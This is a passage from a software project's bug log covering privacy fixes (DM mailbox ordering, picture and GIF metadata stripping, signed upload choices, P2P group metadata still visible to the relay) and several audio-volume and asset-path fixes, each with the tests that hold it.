  - *A wall screen offers no Full window; its videos play in their rows and are heard from the screen.* Why not move the screen's video into the app screen's window instead: a person at a wall screen points with the look ray while the view holds the pointer, so a window over the app screen could not be closed from there; and a player moved between two egui contexts must remake its picture under each (the context-bound texture rule), twice per use. The wall screen is itself the bigger view. Its set is `ChatVideos::on_a_wall_screen()`; the engine's per-frame step for every page screen, framed or not (`engine::screens::place_page_sound`), hands its videos to the mixer from where the screen is: the falloff to silence at 50 m and the pan by bearing of a film on an in-world screen, on the world-sound bus under the master volume, the row's volume bar and Mute on top, sent only when the mix moves (`VideoView::sync_sound_at`, `SoundPlace`). A view dropped before its finished fetch was read now takes it and deletes the copy (and any conversion of it) in its `Drop`.
  - *Full window is laid out from the bottom up* (`draw_video_window`): its body held to `body_room`, Close the window and the controls (with any words under them) measured first where nobody sees them, the picture's box given the height they leave; and its title, the video's name, cut to the window's width (with the height fixed, a long name still widened the window past a 585-point screen, 1024x640 at 175%).
  - *Replies are shown at once, the world's own lines still held.* A system marks which a line is by the channel it writes to (`humanity_systems::notices`: `reply` for the answer to a page's request, `world` for what the world says on its own), never by its words; `engine/world_hold.rs` `take_notices` shows replies at once and holds world lines until Enter. Replies now: crafting's refusals and an instant craft's result, the farm's Plant, Water, Fertilize, Harvest, pest control, row covers, hand pollination, hives, soil amendments, weed control and sowing from the backpack, and the Mining panel's Launch, Repair and Cancel. World lines: flowering, pests and weeds appearing, the feeder running dry, a craft finishing or pausing, the drone's trips, quests, "While you were away".
  - *Held by* `chat::inline_video::tests::a_wall_screens_chat_plays_in_its_rows_offers_no_full_window_and_deletes_its_copy`, `a_view_dropped_before_its_fetch_was_taken_deletes_the_copy`, `full_window_keeps_close_inside_it_at_every_size_and_font_size` (4 screens x Font Size 100% to 200%); `engine::screens::sound_tests::a_wall_screens_video_is_mixed_from_the_screen_with_its_volume_and_mute`, `a_wall_screens_video_at_half_row_volume_is_mixed_at_half_not_a_quarter` (the row's volume goes in once, as `compose_mix`'s `own`, the argument the in-world screens' strip bar gained the same day) and the device test `a_wall_screens_playing_video_is_handed_to_the_mixer_with_its_volume_and_mute` (ignored by default: it needs a sound device; the mix rules it shares with the in-world screens, `compose_mix` and `mix_moved`, moved down to `crate::media` so the chat's widget does not reach into the engine); and `engine::world_hold::tests::on_the_picker_a_craft_at_an_unpowered_station_answers_at_once_while_the_garden_waits`, each seen red first; the snapshot `chat_video_window_short`; and `just verify-runtime`.

## BUG-259: the DM mailbox's row order paired a message with its sender's own copy (FIXED 2026-11-06, found 2026-11-06)

**Found by** the agent fact-checking a privacy comparison post (`docs/outreach/posts/DRAFT-privacy-compared-notes.md`, A.2 and B). The sealed-sender mailbox (2026-08-23) stores no sender, but `dm_mailbox` was `id INTEGER PRIMARY KEY AUTOINCREMENT`: rows numbered, and stored, in arrival order. Both apps sent a DM's recipient copy and the sender's own copy one right after the other (the website `web/chat/chat-ui.js`: recipient then self; the desktop `src/gui/pages/chat.rs`: self then recipient; control messages, passes and file offers likewise), padded to the same size. So a copy of the database (a court order, a breach, a backup with its key) usually showed two neighbouring rows of one size, one addressed to the recipient and one to the sender: who wrote to whom, day by day, across the 30-day window. Confirmed in the code before the fix.
- **Fixed, the relay** (`src/relay/storage/dms.rs`, `mod.rs`): the table is WITHOUT ROWID, PRIMARY KEY (to_key, id), and `id` is per mailbox, `received_day << 20` plus the row's place in that mailbox's own mail that day, so every mailbox's first envelope of a day has the same number and nothing finer than the day is kept (the day stays: the expiry the operator sets is kept to the day, 1 to 365). Devices page exactly as before ("after the last number I saw"). A cleared mailbox (`mailbox_purge`) keeps one empty marker holding its last number, so mail the same day still numbers above what devices read to (never handed out; not counted in the export's queue or the stats; listed in the export as `dm_mailbox_cleared`; ages out with the window). The live table is rebuilt in the upgrade transaction keeping every envelope WITH its number (renumbering would make every device fetch the window again; dropping would lose unfetched mail); those rows keep their arrival-order numbers until they age out (30 days by default), and backups taken before keep the old order as long as they are kept.
- **Fixed, both apps**: every `dm_put` to the person's own key (their copy of a message, of a follow, a pass, a permit, a file offer, and a choice note, which goes beside a pass) leaves a random 20 s to 2 min later, in order (`src/net/self_mail.rs`, held by `WsClient::send`; `web/shared/self-mail.js`, attached to every socket Chat opens). Decided over the other two options in the brief: keeping the copy off the relay entirely (own-device sync) would leave the relay knowing least, but no such route works with a device asleep (the website's device-to-device sync needs both online); batching would put a burst of the sender's own copies in one place, itself a tell. Notes that pair with nothing and keep their own "not sent yet" mark go at once (`send_now`, `hosSelfMailSendNow`: block notes, task notes, the allow list). Copies still waiting go when a connection closes while up, move to the next connection of the same server and identity, and on the website when the page is left; only a crash in that minute or two loses one, and then only for the person's other devices.
- **What is still true** (said in `docs/outreach/how_your_privacy_is_built.md`): the server sees sender and recipient at the moment of sending; the write-ahead log and the continuous backup keep page-write order, which on a very quiet server can still suggest a pair. The follow-up that would end the pairing for good is the sender's copy kept off the relay (own-device sync that works with a device asleep), or cover traffic: not built.
- **Held by**, each seen red first: `storage::dms::tests::the_stored_rows_do_not_pair_a_message_with_its_self_copy` (red: the AUTOINCREMENT table had a rowid), `numbers_keep_rising_after_the_mailbox_is_cleared` (red with the marker step taken out: the new envelope took 21772632064, below the device's 21772632066), `opens_the_arrival_order_mailbox_and_rebuilds_it_by_mailbox` (red before the rebuild), the handler guard `interleaved_dms_deliver_and_keep_sent_history_with_per_mailbox_numbers`; `src/net/self_mail.rs`'s unit tests and `gui::pages::chat::self_mail_tests` (a typed DM: only the recipient's copy at once, mine between the limits, the same signed message sealed to me); `scripts/tests/self-mail-web.test.js` (the limits read from the Rust, the queue, a real `pqBuildDmPuts` DM through an attached socket, every Chat socket attached: red with the attach line out of `app.js`).
- **The migration review (2026-11-06) added**: the upgrade is FORWARD-ONLY once it has succeeded (the release before inserts mail with no `id`, so every `dm_put` would be refused): roll forward, never revert (`docs/INCIDENT-PLAYBOOK.md`, "The relay will not start after an update"; `docs/ai/release.md`). An erase deletes the marker with the rest, so a same-day sign-up there numbers mail below a device's old place: both apps now reset that server's mailbox read position on `account_erased` (desktop `DmStore::reset_read_position` from `account_erased_on_server`, test `account_erased_resets_the_mailbox_read_position`, red with the reset doing nothing: left 21772632070; website `hosDmStore.resetReadPosition` from app.js, test in `scripts/tests/erase-sign-up-again.test.js`, red with the call taken out). `a_cleared_mailbox_marker_is_exported_and_erased` holds the marker in the export and gone after an erase (red with the export line out: left None). `pool.rs` `read_pool_rejects_writes` inserted with no `id`, so it failed on NOT NULL anywhere and proved nothing: it now writes a valid row, expects SQLite's READONLY, and the writer takes the same row (red with the write sent through the writer).
- **Followed by** BUG-262 (2026-11-07): the rows the rebuild kept with their arrival-order numbers are dropped by the next upgrade instead of aging out; and `docs/design/unpairable-dms.md`, the plan for ending the pairing for good (your own copies off the mailbox, cover traffic).

## BUG-260: a picture the server could not clean was stored with its location, and `keep_metadata=1` needed no more than the session token (FIXED 2026-11-06, found 2026-11-06)

**Found by** the same fact-check (notes B): `src/relay/upload_rules.rs` `finish_picture` stored the original bytes when the strip could not walk a picture (`strip_image_metadata` failed open), so a damaged or unusual JPEG, PNG or WebP kept its GPS position on a public address. Both apps already cleaned on the device and refused such a file for a public place, so the hole was the server's own safety net, reachable by any client. Separately, `keep_metadata=1` (store as it came) was a bare query flag: anything holding the session's upload token, which travels in the address, could set it.
- **Fixed, safe by default, the person decides** (the operator, 2026-11-06: "can we have an option to send or refuse?"): a picture whose structure does not walk is refused with 422 and plain words (`PICTURE_UNREADABLE`; humanity_protocol `try_strip_image_metadata` says None), never stored. 422 is now the upload routes' one "could not be cleaned" code (`CANNOT_CLEAN`: pictures, videos, HEIC/AVIF photos; the resumable upload's hash mismatch moved to 409; a poster picture's own failure is 415), held by a test. Both apps ask "Send it anyway, or don't send?", "Don't send" first and holding the focus, each button with its hint (words `upload_keep.*`): in the chat's attach step for a public file their own clean could not check (which used to refuse it), and as a question when the server answers 422. "Send anyway" sends the file exactly as picked with `keep_metadata=1` AND the person's signed choice: Dilithium3 over `hum/upload-keep/v1\n{key}\n{BLAKE3}\n{ts}` (`KeepChoice`: the single upload's `keep` part before the file, the resumable start's `keep` beside its `blake3`), checked against the uploader's key and that very file, within 15 minutes. Without it, or altered, for another file, by someone else, or stale: 403, nothing stored. The switch "Remove location and camera details" turned off signs the same choice (chat, Shared Files and Media on both apps). No remembered "always send": each file is asked about.
- **Which formats**: JPEG, PNG and WebP stripped (EXIF, XMP, IPTC, comments, text chunks), refused when they cannot be walked; HEIC/AVIF photos' EXIF and XMP blanked, refused when unreadable (unchanged); MP4-family videos' location boxes blanked, refused when unreadable (unchanged); GIF stored as it is (no standard location field; an editing program can still write XMP into one: a follow-up, not built); a location inside a video's own picture stream is not caught.
- **Held by**, each seen red first: `relay::upload_rules::keep_tests` (`a_picture_the_server_cannot_clean_is_refused_not_stored`, red against the fail-open strip; `keeping_its_details_takes_the_persons_signed_choice_for_this_file`, red with `keep_metadata=1` honoured on its own; `an_uploads_422_means_only_could_not_be_cleaned`, red with the hash mismatch still a 422); humanity_protocol `a_picture_that_does_not_walk_cannot_be_cleaned`; `gui::pages::chat::attach_send::keep_tests` (the attach step asks in a public room; Send anyway goes as picked, its signed choice passes the relay's check and the desktop's very body is stored by the relay's route; the server's 422 asks instead of failing); `scripts/tests/upload-keep-web.test.js` (the signed text read from the Rust; the chat asks, the Files pages and the protected setup refuse; on a 422 the question appears, Send anyway re-sends signed, Don't send sends nothing; red against the files from before).
- **The migration review (2026-11-06) added**: the desktop's Media upload read a 409 with no `offset` as "wait and ask again", so the hash mismatch (409 since this fix) ended as "This upload is no longer on the server" after asking, the server's words lost; a 409 with neither `busy` nor `offset` now fails at once with the server's words (`src/gui/pages/files/resumable.rs`; test `a_file_that_does_not_match_its_hash_says_the_servers_words`, red against the old client). The website already showed them.
- **Followed by** BUG-263 (2026-11-07: GIFs lose their comments and XMP, in all three cleans) and BUG-264 (the same day: the Files page asks too).

## BUG-261: the server that carries a P2P group can read its name, its members and who posted when (OPEN, found 2026-11-06)

**Found by** the same fact-check, confirmed in the code 2026-11-06. What is said in a group is end-to-end encrypted (AES-256-GCM under a per-epoch key sealed to each member, `src/net/group_e2ee.rs`; `docs/reference/cryptography.md`, "P2P group messages"), but a group is a set of signed objects the relay stores and projects where it can read them: `p2p_groups.name` (the `group_v1` payload's name, in plain text) and its creator, `p2p_group_roster` (every member's key and when they joined or left, from `group_member_v1`), the epoch key objects naming each member's fingerprint, and `p2p_group_messages.author_fp` and `created_at` beside each message (and the signed object's own author and time in `signed_objects`). So a copy of the relay's database shows who talks with whom in groups, and when, though not what. (The plaintext `groups`/`group_members`/`group_messages` tables CLAUDE.md names as removed are gone; this is the P2P system's own projection, `src/relay/storage/groups_p2p.rs`.)
- **Fix direction** (not built): the certificate pattern the relay already uses for friendship passes, and the P2P groups design's own signed membership (`docs/design/p2p-groups.md`): the group's name sealed like its messages (under the epoch key); membership held by the members as signed entries they exchange among themselves, the relay keeping at most an opaque group id and what it needs to deliver (a member proves membership with a group-signed pass when posting, checked statelessly, the way a friendship pass is); each message's author inside its sealed part (signed there, as a DM's sender is), with times coarsened like the mailbox's. Messages padded like DMs. Its rungs need the group object format changed on both apps and the relay together, so it is planned as its own piece of work (PRIORITIES TIER 1).
- **Narrowed by BUG-284** (2026-11-08): these were also SERVED to anyone (the object list, a group's id, `/api/v2/groups?pubkey=`); now only the group's members can read them from the server, each read signed. What this entry names, the carrying server and its linked servers being able to read the name, the members and who posted when, is unchanged and still open.

## BUG-262: the DM mailbox kept the rows it had numbered in arrival order, to age out over 30 days (FIXED 2026-11-07, found 2026-11-07)

**Found by** the operator's review of BUG-259 (2026-11-07). The rebuild that made `dm_mailbox` keep rows by mailbox carried every envelope over WITH its arrival-order number (1, 2, 3...), so devices would not miss mail; on the live database those rows, which still pair a message with its sender's own copy by number, would stay until they aged out of the 30-day window. The operator: "Just drop them now. Let's not bother with backwards compatibility until v1.0. At least not until people are regularly using the chat." He accepts that envelopes not yet fetched are lost.
- **Fixed** (`src/relay/storage/mod.rs`, `src/relay/storage/dms.rs`): the upgrade deletes every row numbered below `dms::OLD_NUMBER_CEILING` (2^32), envelopes and the marker of a mailbox cleared while it held only old numbers alike, and nothing else. Why the line cannot cut a new row: `next_number` never gives less than its day shifted up by 20, and any day after 1981-03-20 (unix day 4096) shifted up by 20 is at least 2^32 (a compile-time assertion holds the two together); why it catches every old one: an old number counted envelopes, and 2^32 of them in the old table's 75 days would have been over 600 a second. It runs on every start and finds nothing after the first. A marker numbered from its day stays, so a cleared mailbox's floor holds. The rebuild of a table still in the arrival-order shape no longer copies its rows (all of them old-numbered): it drops the table and makes the new one. Devices need nothing: their next fetch ("after the last number I saw") finds the new numbers above any old place. Forward-only as before (`docs/INCIDENT-PLAYBOOK.md`, which now says a restored backup gives the dropped rows nothing back: the next start deletes them again). The Library's "Who Can Read Your Messages" and "How Your Privacy Is Built" no longer say old envelopes keep their order for 30 days. The live server is untouched by this work: the deploy runs the upgrade.
- **Held by**, seen red first: `storage::dms::tests::opening_drops_every_old_numbered_row_and_nothing_else` (an old-numbered envelope to Bob and one to Alice, an old-numbered marker of Carol's, two new envelopes of Bob's and a new marker of Dave's; after opening only the three new rows are left, a device of Bob's that read to 7 gets the new mail, Dave's floor holds, and a second open changes nothing; red before the migration existed: "only the old-numbered rows are gone", left keeping all six rows); `opens_the_arrival_order_mailbox_and_rebuilds_it_by_mailbox` (now: no old row kept; red against the upgrade from before: "no old-numbered row is kept", left 3).

## BUG-263: a GIF was stored and sent with its comments and its XMP, which an editing program can fill with a location (FIXED 2026-11-07, found 2026-11-06)

**Found by** the BUG-260 fact-check, which documented it as a limit: GIF has no standard place for a location, so every strip passed GIFs through untouched, but an editing program writes XMP (location fields included) into a GIF's application block, and its comment blocks say whatever they were given. The operator, 2026-11-07: "Let's do that."
- **Fixed, the same walk in all three cleans** so they agree byte for byte: the relay's strip (`crates/humanity-protocol/src/strip_metadata.rs` `walk_gif`, through `try_strip_image_metadata`, so every upload route), the desktop's own clean (`src/net/file_clean.rs`: GIF is a picture it cleans, a copy for Add to Files too) and the website's (`web/shared/strip-metadata.js` `walkGif`, which `web/shared/upload-clean.js` now runs on GIFs). Removed: comment blocks, every application block but looping (NETSCAPE2.0, ANIMEXTS1.0) and the colour profile (ICCRGBG1 012), extension blocks of kinds the GIF standard does not define, bytes after the trailer. Kept byte for byte: the header, the colour tables, every frame, each frame's graphic control block (timing, transparency) and the plain-text blocks. A GIF that does not walk (cut off, a byte where a block should start, a block running past the end) follows BUG-260's rule: refused by the relay with 422, asked about by the apps ("Send anyway" signs the choice). One that ends after a whole block without its trailer was read through and is cleaned as it is. Both describes (Rust and web, held together by `scripts/tests/describe-agree.test.js`) now name a GIF's comment and the place in its XMP on the attach step.
- **The rule, written down** at the top of `strip_metadata.rs` (the plain-text and colour-profile question the brief asked to settle by it): what the picture is made of stays (pixels and frames, colour tables and the colour profile, animation, its timing and looping, transparency); words and data about the picture that no viewer is shown go (EXIF, XMP, IPTC, comments, text notes, timestamps, programs' blocks, bytes after the end). A GIF's plain-text block stays: the standard defines it as text drawn on the picture, removing it would also move which frame the graphic control block before it times, and no program writes a location or a name into one. The colour profile stays, as a JPEG's ICC segment always has.
- **Held by**, seen red first: humanity_protocol `a_looping_gif_loses_its_comment_and_xmp_and_keeps_the_loop_and_frames_byte_for_byte` (a real three-frame looping GIF from the image crate's encoder, with a comment, XMP GPS, ImageMagick's IPTC block, an unknown extension and words after the end: the strip gives back exactly the encoder's bytes, every frame decodes the same; red with the "image/gif" arm out of try_strip_image_metadata: "the comment is gone") and `a_gif_that_does_not_walk_cannot_be_cleaned` (red the same way: "cut off inside a frame" came back Some; and the existing a_picture_that_does_not_walk_cannot_be_cleaned now expects None for a junk GIF); `net::file_clean::tests::a_gif_leaves_without_its_comment_and_xmp` (red against the file_clean.rs from before: "gif-comment-xmp.gif: Cleaned { changed: false, unchecked: false }"); `scripts/tests/strip-metadata.test.js` "a looping animated GIF loses its comment and XMP..." (red against the strip-metadata.js from before: {"kind":"gif","changed":false,"unfinished":false}) and "a GIF that does not walk..." (red: "cut off inside a frame"), and its agreement check against the Rust, now with GIFs whole, damaged and cut at every length (9,582 inputs, 246 GIFs changed, all identical); `scripts/tests/upload-clean-web.test.js` "a GIF is cleaned to the strip's own bytes..." (red against the upload-clean.js from before: "the GIF's comment and XMP are removed"). New shared fixtures `tests/fixtures/describe/gif-*.gif` (and `gif.gif` is now a real looping GIF), written by `scripts/make-describe-fixtures.js`.

## BUG-264: the Files page refused a file its clean could not check, and pointed at the switch, where the chat asks "Send it anyway, or don't send?" (FIXED 2026-11-07, found 2026-11-06)

**Found by** BUG-260's own review: the chat asks since BUG-260, but Add to Files, Shared Files and an item's Edit (both apps) still refused such a file with "To share it with everything in it, turn off 'Remove location and camera details'" (the desktop's Shared Files and Add to Files even drew Upload enabled, then refused it on the worker). The operator, 2026-11-07: "Let's do that."
- **Fixed, with the chat's own pieces**: the words by key (`upload_keep.*`), "Don't send" first and holding the focus, "Send anyway" second, each with its hint; "Send anyway" sends the file exactly as picked with `keep_metadata` and the person's signed choice (BUG-260's `KeepChoice`); the switch turned off still signs the same choice. Web: `web/shared/upload-clean.js` `decide` asks for every public place (the `canAsk` flag and the refusal words `publicRefused`/`publicKeepHint` are gone), `keepAnswers` (the two buttons) and `askSendAnyway` (the question in its own window, moved out of `web/chat/chat-messages.js`, which now calls it), used by `web/pages/files-add.js` (Add to Files: the two answers in place of Upload; an item's Edit: the window) and `web/pages/shared-files-upload.js`. Desktop: `attach_step::keep_answers` (the chat's attach step and its 422 question now draw them too), `widgets::Button::take_focus` (focus while nothing else holds it, so Enter answers "Don't send"), `files/add.rs` (`Form::anyway`), `files/shared_upload_step.rs` (`Outcome::NotSent`), and for an item's Edit, which has no look of its own, the upload worker stops before anything is sent with `Event::Unchecked` (`files/resumable.rs` `CleanStop`, replacing the old refusal words `NOT_CHECKED_FILES`) and the page asks (`files/uploading.rs` `draw_keep_ask`, `send_anyway`).
- **Not in this fix** (a follow-up): a 422 from the server at a Files upload's finish (the web's HEIC case) still shows the server's words on both apps instead of the question; the chat asks there. **Done the same day: BUG-275** (and BUG-276, the chat's question under the protected setup).
- **Held by**, seen red first: web `scripts/tests/files-web-files.test.js` 3 (red against the files-add.js and upload-clean.js from before: "a cut video: the chat's question", actual the old refusal), `drop-files-web.test.js` 3b (an item's Edit; red: "dont-send: the question opens", actual null) and 7b (Shared Files; red: "the chat's question", actual the old refusal), `upload-keep-web.test.js` 2 and `upload-clean-web.test.js` 5 (red: "every public place asks" / "a public place asks", actual 'refuse'); desktop `gui::pages::files::keep_ask_tests` (`add_to_files_asks_about_a_file_it_could_not_check` red with the form's question taken out: "'Don't send' is never drawn", `shared_files_asks_about_a_file_it_could_not_check` red with the step's question taken out: "'Don't send' is drawn", `an_upload_that_could_not_be_checked_is_asked_about` red with the worker failing such a file as before: "the page asks").

## BUG-265: Settings > Audio > Sound levels' Play used the interface volume for the chimes, while the game played them on the sound-effects volume (FIXED 2026-11-07, found 2026-11-07)

**Found by** the critic's review of the 2026-11-07 audio merges (the music engine, Sound levels, loudness), confirmed by reading and by the red test below. `sound_levels::play` previewed each sound on its catalogue bus (`bus = "ui"` for the notification, the chat chime, the bright "success" sound, the menu-open and the item pickup in `data/sounds.toml`), but the game raised those through `EngineState::pending_sfx` (a notice's sound from `engine/notify.rs`, the pickup from `death_pack.rs` and the gather in lib.rs), and both drains (lib.rs and `tray_window.rs`) played every queued sound with `play_sound_vol`, which forces the sound-effects bus. With the UI Volume at 0 a notice still chimed and its Play was silent; the existing test compared the preview with a one-shot on the same bus, so it could not fail.
- **Fixed** (the catalogue is the source of truth, and the planned Notifications volume is built, `docs/design/loudness.md` rung 4): `engine/sfx.rs` is the one drain, used by lib.rs's audio stage and the hidden window's tick: each action's sound and each ECS system's plays on its catalogue bus (`SoundCatalog::bus_or_default`, through `play_sound_bus`, which now returns the amplitude), the click too; a notice's sound goes on its own queue (`pending_notice_sfx`) and plays on the new "notifications" bus whatever file it is (the "soft" and "pop" choices are the menu-open and pickup files, interface sounds elsewhere), so turning the clicks down never silences a notice. `AudioManager` gains the "notifications" bus and its volume (`bus_volume` says which slider each bus follows); Settings > Audio > Volumes gains Notifications Volume (words and hint by key, saved as `AppConfig::notifications_volume`, default 1.0), pushed with the others by `sfx::sync_volumes`. Moved to the notifications bus: `sfx.notification`, `sfx.chat_message` and `sfx.success`, the three sounds a notice plays and nothing else does (`[buses]` in `data/audio/loudness.toml` maps the bus to the notification kind, so their old `category` lines went; "success" is now levelled as a notification). Left on "ui": `sfx.error` (it answers the person's own action, as a click does, and no notice plays it), the menu sounds, the pickup and drop. The website has no Notifications volume, and says why in loudness.md: every sound it plays is a notice's, it has no volume slider for any sound, only each sound's level.
- **Held by**, seen red first: `engine::sfx::tests::a_chime_plays_at_its_play_level_on_the_notifications_volume` (UI Volume 0, sound effects 0.3, notifications 0.8: each chime from the game's queue at exactly Play's amplitude, a notice's too, audible, the Notifications volume moving both alike; a notice's "soft" sound still plays; the pickup follows the UI Volume to silence; red against today's drain and catalogue: "sfx.notification: the game's queue plays it at Play's level (left: 0.029528577553540915, right: 0.0)"), `config::tests` (the default).

## BUG-268: the sound catalogue, the loudness data and Sound levels read a relative "data" and "assets", and a downloaded build shipped no sounds at all (FIXED 2026-11-07, found 2026-11-07)

**Found by** the same review (lower finding 4), checked against how the app finds its folders: `find_data_dir` (lib.rs) resolves the data folder wherever the process starts and stores it in `humanity_core::storage::DATA_DIR`, and the music reads that (`state.data_dir`), but `EngineState::sound_catalog` loaded `"data"`, `AudioManager`'s loudness data `"data"`, Settings > Audio > Sound levels `"data"` and `"assets"`, and every game sound was played from `"assets/<path>"`, all relative to the working directory. Started from anywhere but its own folder (a terminal elsewhere, a shortcut with no "Start in"), the app found its world and its music but no sound catalogue (every sound on its fallback path), no loudness levels, an empty Sound levels list and no sound files. And checking the shipped layout (`.github/workflows/build-desktop.yml`) showed the bundle and the data archive copy `assets/icons`, `shaders`, `models` and `textures` but never `assets/audio`: a downloaded build had no sound effects, clicks or chimes at all, whatever the paths. (An installed copy, its data extracted to `%APPDATA%\HumanityOS\data` from the exe's embedded files, has no `sounds.toml` and no music data either: neither is embedded. Not changed here.)
- **Fixed**: `humanity_core::storage::assets_dir()` (and `assets_dir_for(data)`): the `assets` beside the resolved data folder, the folder above `data/` that holds both, as `AssetManager::resolve_model_path` finds models; it is the relative "assets" only when the data folder was never resolved (a test). The sound catalogue and the particle definitions load from the resolved data folder (lib.rs), `AudioManager` reads its loudness data from `storage::data_dir()`, Sound levels reads `storage::data_dir()` and the assets beside it (`SoundLevelsUi::for_data`), and every game sound and Play spell the path with `sounds::asset_path(assets_dir, path)`, one spelling so both share one decoded copy. The desktop bundle and the data archive now carry `assets/audio` (0.3 MB).
- **Held by**, seen red first: `gui::pages::settings::sound_levels::tests::the_section_reads_the_folders_the_app_resolved` (an app folder in the temp folder, its `data/sounds.toml` naming one sound whose file is in its `assets/`: the section lists exactly that sound while the tests run from the repo root; red with `for_data` keeping the relative "assets": "the assets beside the data folder (left: "assets", right: the temp app folder's assets)").

## BUG-271: a sound on the "ambient" bus followed the sound-effects volume, and the ambience volume was never read (FIXED 2026-11-07, found 2026-11-07)

**Found by** the same review (lower finding 1): `AudioManager::one_shot` routed "ui" to the interface volume, "music" to the music volume and everything else to the sound-effects volume, so the fifteen `bus = "ambient"` entries of `data/sounds.toml` ignored Settings > Music's Ambience Volume, which `AudioManager` held (`ambience_volume`) but nothing read; it was pushed only from inside the music's frame, after that frame's early returns.
- **Fixed**: `AudioManager::bus_volume` has its "ambient" arm (the ambience volume) beside "notifications" (BUG-265); `voice` keeps the sound-effects volume, said in the doc. The ambience volume is pushed with every other volume whenever it moves (`engine::sfx::sync_volumes`), not from the music's frame.
- **Held by**, seen red first: `engine::sfx::tests::every_bus_has_its_own_volume` (each bus's slider, and every bus the catalogue names has one; red with the "ambient" arm out: "the ambient bus is the ambience volume (left: 0.3, right: 0.6)").

## BUG-266: Settings > Audio > Instruments said the music played parts it never played, and an install reached the music only after 30 s without it (FIXED 2026-11-07, found 2026-11-07)

**Found by** the critic's review of the 2026-11-07 audio merges, confirmed by reading: `draw_uses` (`src/gui/pages/settings/instruments.rs`) printed "plays the {part} part" for whichever instrument `choose()` picked, but only the harp, the steel pan and the deep drum were named by any mood (`data/music/moods/*.ron`), and `score::attach` attaches only named parts: the keys and guitars packs, the core piano, strings, vibraphone, glockenspiel, bells and glass were listed as playing and never heard. An install or removal reached the music only when a new score started (`engine/music.rs`), after 30 s of no music.
- **Fixed, both ways.** (1) The section tells the truth: `PacksUi::used_parts` (the parts the moods' roles and the styles' added roles and palettes name, `score::named_parts`) and, for any other part, "for the {part} part, which the music does not use yet" (`instrument_packs.use.not_used_yet`, words by key); `data/music/parts.ron` marks those parts `not_used_yet` (strings_mid, pizzicato strings, solo violin, bowed vibraphone, tubular bells, hand chimes, glass, marimba, xylophone, timpani, frame drum, gong). (2) The music uses the instruments its synthesised voices stood in for: the calm moods' pads are the string sections (`strings_high` for the soft saw pad, `strings_low` for the dark pad), their bells the glockenspiel (mothership calm, garden morning, tension's alarm, action) or the vibraphone (menu, night watch), their drones the double bass (`bass_strings`, the strings pack); lo-fi's comping keys the piano, its lead the guitar (the guitars pack) and its melody the handpan, low (D3 to A4, the percussion pack's Hang; the steel pan for its missing notes and without the pack, `fallback_part`). Each falls back to the synthesised voice named beside it. A palette entry can now name a part and a register of its own (`style::PaletteEntry`). The strings are 8 s recordings with no loop points and a calm chord lasts up to 13 s, so a `sustained` part's recordings are held by a crossfaded loop (`SampleZone::loop_xfade`, equal power over 0.3 s, `score::soft_loop`), and levelled over a chord's length (8 s, the synthesised pad's slow attack included) instead of the first second, which had set them 5 to 8 dB too quiet. To stay within music.md section 14's 64 MB, recordings are kept as 16-bit frames (`instrument::SAMPLE_SCALE`) and only the parts the styles in use can sound are decoded (`score::sounding_parts`: the piano only with lo-fi, the pads' strings only with a style that keeps the pads); a change of style rebuilds at the next phrase. (3) An install or removal (`instrument_packs::ui::installed_generation`) builds a new score on the worker, which takes over at the playing one's next phrase (BUG-270's runtime); `score.rs`'s comment and `remove_hint`'s promise ("from the next piece on") are now true.
- **Measured** (the ignored `engine::music::runtime_tests::the_score_with_recordings_measured`, 60 s with the core set attached, 128-frame blocks): mothership calm -20.1 LUFS, true peak -4.4 dBTP, 0.034 ms a block (0.054 at the 99th percentile), 17 voices at most; night watch -19.1, 0.029 ms; garden morning -19.6, 0.016 ms; menu -20.2, 0.031 ms; lo-fi -19.0, 0.028 ms; action at 0.9 -16.4, 0.116 ms (0.165 ms at the 99th, 54 voices). The decoded recordings take 54.7 MiB in the default style (30.6 MiB with lo-fi), against 23.4 MiB for main's three parts at 16 bits (46.6 MiB at 32 bits before). Every calm block is under the 0.05 ms mean budget, cheaper than the synthesised voices it replaces (0.041 ms for mothership calm before). The calm moods sit 1 to 2 LU under the -18 LUFS music target with the recordings (they are levelled to -18 with the synthesised voices, which still render there): music.md rung 5's self-meter is the planned fix.
- **Held by**, seen red first: `instrument_packs::data_tests::every_part_listed_is_played_or_marked_not_used_yet` (red against the data before: "packs.ron and parts.ron list parts no mood or style plays, unmarked: [bass_strings, bowed_vibraphone, ... xylophone]"), `sustained_recordings_get_a_crossfaded_loop` (red with `attach` making no loop: "the violins' zone for middle C loops (None, 0)"), humanity_music `a_sustain_without_loop_points_is_held_past_its_end` (red with the voice ignoring `loop_xfade`: "no jump while held: 0.2261 against the recording's own 0.0082"; its first version, a sine of whole cycles round the loop, passed red and was rewritten), `engine::music::runtime_tests::an_install_reaches_the_playing_music_at_the_next_phrase` (red with the rebuild on a new install generation taken out: "not reached in 1200 frames"), humanity_music `an_exact_key_recordings_missing_notes_play_on_a_recorded_fallback` (the Hang's missing notes on the recorded steel pan, its `fallback_part`, and on the synthesised one when both lack a note; found while wiring the handpan: a voice refused any recorded fallback, so those notes went silent; red against that: "a key the Hang lacks plays on the recorded steel pan (left: None, right: Some(20))").

## BUG-267: the live score ignored the "turn off all reuse" switch (FIXED 2026-11-07, found 2026-11-07)

**Found by** the same review, confirmed by reading: `crates/humanity-core/src/reuse.rs` and `src/instrument_packs/mod.rs` said decoded samples were decoded again for every note with the switch off, through `samples::SampleBank`, but the app never used `SampleBank` (only `library_tests.rs` did): the score decoded once and kept its samples for its life, and `MusicRuntime.lib` (the data the frame picks moods and places from) was kept across frames without asking `reuse::enabled()`. CLAUDE.md: a reuse that does not obey the switch is a bug.
- **Fixed** (`src/engine/music.rs`): `SampleBank` is the path the music decodes through, on its worker thread; with reuse on it keeps decoded recordings between builds (emptied when what is installed changes, and when the music is let go). With the switch off a new score is built once every phrase from the files read again (the moods, styles and places, the instruments) with every recording decoded again (the bank keeping nothing), and takes over at the next phrase boundary, so every phrase after the next is played from fresh data; the data for the hum and Settings' lists is read again every 5 s. Both comments now say this.
- **Held by**, seen red first: `engine::music::runtime_tests::with_reuse_off_an_edited_mood_reaches_the_playing_score` (the score playing at 120 bpm; the mood file's tempo edited to 90: with reuse on the playing score keeps 120, with it off a new score at 90 takes over; red with the rebuild each phrase taken out: "not reached in 2400 frames", 40 s of audio still at 120); the existing `decoded_samples_obey_the_reuse_switch` now holds the bank the app uses.

## BUG-269: nothing made the music quieter for a chat video, and a page or Escape stopped the music and the hum (FIXED 2026-11-07, found 2026-11-07)

**Found by** the same review, confirmed by reading: a chat video playing (on the app's screen, docked, in its Full window, or on a screen in the world) played over the score at full level, and any page or Escape set `in_world` false (`engine/music.rs`), so the music and the hum faded out completely, where music.md (sections 8 and 12) wants the escape menu to keep the music about 6 dB down and other sound to win.
